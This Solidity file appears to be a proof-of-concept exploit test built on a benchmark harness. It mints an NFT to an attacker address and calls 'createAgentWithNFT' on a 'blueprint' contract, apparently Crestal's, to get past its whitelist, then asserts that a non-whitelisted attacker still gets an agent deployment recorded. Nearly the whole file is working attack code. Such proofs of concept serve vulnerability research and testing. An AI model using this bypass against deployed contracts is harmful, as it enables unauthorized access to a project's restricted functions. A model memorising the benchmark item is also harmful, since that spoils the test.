// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_201_L07_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }
}

contract Exploit_201_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE1);
        _attacker(attacker);

        SimpleNFT_201_L07_r1 nft = new SimpleNFT_201_L07_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        string memory prop = "base64Proposal";
        string memory url = "https://app.crestal.network";

        // Non-whitelisted attacker creates a public project + deployment request.
        bytes32 projectA = keccak256("projectA");
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(projectA, prop, url);

        // Bypass whitelist by creating an agent through the NFT path on a fresh project.
        bytes32 projectB = keccak256("projectB");
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            projectB,
            prop,
            address(0),
            url,
            uint256(1)
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        bytes32 requestID = keccak256(
            abi.encodePacked(block.timestamp, attacker, prop, block.chainid, projectB, uint256(0))
        );

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        assertEq(blueprint.getLatestDeploymentRequestID(attacker), requestID, "agent request not recorded");

        (, , bytes32[] memory deploymentIds) = blueprint.getProjectInfo(projectB);
        assertEq(deploymentIds.length, 1, "agent deployment not created");
        assertEq(deploymentIds[0], requestID, "wrong deployment id");
    }
}
